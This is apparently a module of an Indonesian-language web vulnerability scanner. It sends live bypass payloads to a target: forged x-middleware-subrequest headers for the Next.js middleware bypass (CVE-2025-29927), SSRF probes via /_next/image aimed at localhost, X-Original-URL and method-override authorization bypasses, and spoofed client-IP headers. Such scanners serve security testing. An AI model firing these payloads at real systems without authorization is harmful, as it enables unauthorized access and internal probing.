import re

from core import add_finding, log, req, set_module, is_soft404


def _protected_paths(endpoints):
    eps = [e for e in endpoints if e.startswith("/api")][:8]
    return eps or ["/api/auth/me", "/api/admin", "/admin"]


def nextjs_checks(root, session, techs, endpoints, timeout=10):
    set_module("nextjs")
    is_next = any("react" in t.lower() or "next" in t.lower() for t in techs)
    if not is_next:
        return False
    hit = False
    for p in _protected_paths(endpoints):
        for val in ("middleware", "middleware:middleware:middleware:middleware:middleware",
                    "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware"):
            r = req(session, root + p, headers={"x-middleware-subrequest": val}, timeout=timeout)
            if r is not None and r.status_code in (200, 201) and not is_soft404(r):
                add_finding("CRITICAL", "Bypass middleware Next.js (CVE-2025-29927)",
                            f"`x-middleware-subrequest: {val[:20]}...` membuka {p} (HTTP {r.status_code})",
                            p, confidence="confirmed", proof={"header": "x-middleware-subrequest"})
                hit = True
                break
    for u in (
        "/_next/image?url=" + "http%3A%2F%2F127.0.0.1%2F&w=64&q=75",
        "/_next/image?url=" + "http%3A%2F%2Flocalhost%3A80%2F&w=64&q=75",
    ):
        r = req(session, root + u, timeout=timeout)
        if r is None:
            continue
        body = r.text[:1000].lower()
        if "internal response is valid" in body or (r.status_code in (200, 404) and "not allowed" not in body):
            add_finding("HIGH", "SSRF via _next/image", f"Host internal diterima optimizer ({r.status_code})", u,
                        confidence="suspected", proof={"status": r.status_code})
            hit = True
        elif "not allowed" in body:
            log("_next/image: allowlist host ketat (bukan SSRF)", "green")
    return hit


def header_override(root, session, endpoints, timeout=10):
    set_module("header-override")
    hit = False
    for p in _protected_paths(endpoints):
        r0 = req(session, root + p, timeout=timeout)
        if r0 is None or r0.status_code not in (401, 403, 404):
            continue
        for h, v in (("X-Original-URL", p), ("X-Rewrite-URL", p), ("X-Forwarded-Path", p),
                     ("X-Accel-Redirect", p), ("X-HTTP-Method-Override", "DELETE")):
            r = req(session, root + p, headers={h: v}, timeout=timeout)
            if r is not None and r.status_code in (200, 201) and not is_soft404(r):
                add_finding("CRITICAL", "Bypass otorisasi via header override",
                            f"`{h}: {v}` membuka {p} (HTTP {r.status_code})", p, confidence="confirmed",
                            proof={"header": h, "status": r.status_code})
                hit = True
                break
    if not hit:
        log("Header override: tidak berhasil", "green")
    return hit


def ip_trust(root, session, timeout=10):
    set_module("ip-trust")
    target = root + "/api/auth/me"
    base = req(session, target, timeout=timeout)
    base_code = base.status_code if base is not None else None
    hit = False
    for h in ("X-Real-IP", "CF-Connecting-IP", "X-Client-IP", "True-Client-IP", "X-Forwarded-For"):
        r = req(session, target, headers={h: "127.0.0.1"}, timeout=timeout)
        if r is None or base_code is None:
            continue
        if r.status_code != base_code and r.status_code in (200, 201, 204) and not is_soft404(r):
            add_finding("HIGH", "IP trust disalahgunakan",
                        f"`{h}: 127.0.0.1` mengubah {base_code} -> {r.status_code}", "/api/auth/me",
                        confidence="confirmed")
            hit = True
        lim = {k.lower(): v for k, v in r.headers.items()}.get("x-ratelimit-remaining")
        lim0 = {k.lower(): v for k, v in base.headers.items()}.get("x-ratelimit-remaining") if base else None
        if lim is not None and lim0 is not None and lim != lim0:
            log(f"{h}: header ratelimit berubah {lim0}->{lim} (IP trust)", "cyan")
    if not hit:
        log("IP trust: tidak ada bypass", "green")
    return hit
